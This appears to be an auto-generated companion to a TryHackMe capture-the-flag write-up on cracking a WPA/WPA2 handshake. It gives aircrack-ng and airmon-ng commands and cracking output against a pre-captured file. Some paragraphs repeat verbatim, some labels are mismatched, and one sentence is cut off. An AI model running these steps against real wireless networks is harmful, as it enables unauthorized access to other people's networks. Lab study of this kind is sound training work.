# WiFi Hacking 101

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F975F1539062ED4B`
> Repository: Aymwvn/CTF-Writeups
> Original path: hardware/thm_wifihacking101/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/hardware/thm_wifihacking101/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** easy

## Description

This room isn't about breaking into a live network step-by-step on a target box — it's about understanding the full WPA/WPA2 handshake capture-and-crack methodology, then applying it against a pre-captured 4-way handshake file to recover a password offline. The core insight worth holding onto: you never need to be connected to a Wi-Fi network to attack it. Radio traffic is broadcast publicly through the air to anyone with a card in monitor mode — the entire attack is passive listening followed by offline computation.

## Concept

This room isn't about breaking into a live network step-by-step on a target box — it's about understanding the full WPA/WPA2 handshake capture-and-crack methodology, then applying it against a pre-captured 4-way handshake file to recover a password offline. The core insight worth holding onto: you never need to be connected to a Wi-Fi network to attack it. Radio traffic is broadcast publicly through the air to anyone with a card in monitor mode — the entire attack is passive listening followed by offline computation.

## Objective

This room isn't about breaking into a live network step-by-step on a target box — it's about understanding the full WPA/WPA2 handshake capture-and-crack methodology, then applying it against a pre-captured 4-way handshake file to recover a password offline. The core insight worth holding onto: you never need to be connected to a Wi-Fi network to attack it. Radio traffic is broadcast publicly through the air to anyone with a card in monitor mode — the entire attack is passive listening followed by offline computation.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- WiFi Monitor Mode & Packet Capture WPA/WPA2 4-Way Handshake Theory Deauthentication Attacks Offline Password Cracking (aircrack-ng, Hashcat) WPS Pixie Dust Attack Theory PMKID Atta

## Tools

file, hashcat

## Phases

### exploitation: Command Reference — Full Walkthrough

Step 1 — Identify Your Wireless Interface Step 2 — Kill Interfering Background Processes Step 3 — Enable Monitor Mode Step 4 — Scan for Nearby Networks Step 5 — Targeted, Filtered Capture Step 6 — Force a Handshake (Optional but Common) Step 7 — Crack the Password Offline Extra — Convert for GPU Cracking with Hashcat

```bash
iwconfig
```

### exploitation: Command Reference — Full Walkthrough (command 2)

Step 1 — Identify Your Wireless Interface Step 2 — Kill Interfering Background Processes Step 3 — Enable Monitor Mode Step 4 — Scan for Nearby Networks Step 5 — Targeted, Filtered Capture Step 6 — Force a Handshake (Optional but Common) Step 7 — Crack the Password Offline Extra — Convert for GPU Cracking with Hashcat

```bash
sudo airmon-ng check kill
```

### exploitation: Command Reference — Full Walkthrough (command 3)

Step 1 — Identify Your Wireless Interface Step 2 — Kill Interfering Background Processes Step 3 — Enable Monitor Mode Step 4 — Scan for Nearby Networks Step 5 — Targeted, Filtered Capture Step 6 — Force a Handshake (Optional but Common) Step 7 — Crack the Password Offline Extra — Convert for GPU Cracking with Hashcat

```bash
sudo airmon-ng start wlan0
```

### exfiltration: 1. Extracting the Provided Capture

The .cap file is the actual packet capture; the .csv/.kismet files are metadata airodump-ng generates alongside it (network list, GPS-style logging fields, etc.) — not needed for cracking itself.

```bash
tar -xvf Captures_1578171018678.tar.gz
```

### exfiltration: 1. Extracting the Provided Capture (command 2)

The .cap file is the actual packet capture; the .csv/.kismet files are metadata airodump-ng generates alongside it (network list, GPS-style logging fields, etc.) — not needed for cracking itself.

Documented artifact:
NinjaJc01-01.cap
NinjaJc01-01.csv
NinjaJc01-01.kismet.csv
NinjaJc01-01.kismet.netxml
NinjaJc01-01.log.csv

### analysis: 2. Launching the Crack

aircrack-ng confirms it found exactly one valid handshake in the capture matching the given BSSID before committing to the full wordlist run — the "1 potential targets" line is worth watching for; if it reports 0, the capture doesn't actually contain a usable handshake and the whole run would be wasted.

```bash
aircrack-ng -w /usr/share/wordlists/rockyou.txt -b 02:1A:11:FF:D9:BD NinjaJc01-01.cap
```

### analysis: 2. Launching the Crack (command 2)

aircrack-ng confirms it found exactly one valid handshake in the capture matching the given BSSID before committing to the full wordlist run — the "1 potential targets" line is worth watching for; if it reports 0, the capture doesn't actually contain a usable handshake and the whole run would be wasted.

Documented artifact:
Reading packets, please wait...
Opening NinjaJc01-01.cap
Read 589 packets.

1 potential targets

### analysis: 3. Cracking in Progress

Current passphrase here is just the *candidate currently being tested* against the handshake's MIC — not a match. At ~2,700 keys/second on CPU against a 14.3-million-entry wordlist, the full run is estimated at over 90 minutes if the correct password sits late in the list — a good illustration of why GPU-accelerated cracking via Hashcat becomes worth the setup effort on larger wordlists or slower hardware.

**Expected:** Aircrack-ng 1.7
[00:00:37] 98713/14344392 keys tested (2702.92 k/s)
Time left: 1 hour, 27 minutes, 50 seconds                    0.69%
Current passphrase: 06011987

### analysis: 4. Key Found

Only 123,104 keys in (0.86% through the full wordlist) — the password was near the very front of rockyou.txt, which is exactly why the earlier "1 hour 27 min" time estimate never actually panned out; that estimate assumes worst-case position, not average case. Result: the password recovered was a rockyou.txt entry starting with greeneg... — confirming the earlier theory-section point directly: this specific target was cracked purely because it used a common, dictionary-guessable password, not be

**Expected:** Aircrack-ng 1.7
[00:00:48] 123104/14344392 keys tested (2574.71 k/s)
Time left: 1 hour, 32 minutes, 3 seconds                     0.86%

                          KEY FOUND! [ greeneg▓▓▓▓▓▓▓▓ ]

Master Key     : 71 5F 17 D1 D7 9E 70 4D 6E 2E 9C AD 46 F5 45 F5
                  AF 5E 43 48 16 F9 5B AA 14 8F 39 AA FC 5E EB 3B

Transient Key  : B9 F6 A8 68 1A 85 C3 1C 16 30 0E 57 1A 6B B2 08
                  B4 5B 3F A4 86 13 3B 00 00 00 00 00 00 00 00 00
                  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
                  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00

EAPOL HMAC     : 9A 6A 56 EE E4 4E 42 A3 14 71 26 9F E0 E2 93 04

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `hardware/thm_wifihacking101/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/hardware/thm_wifihacking101/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
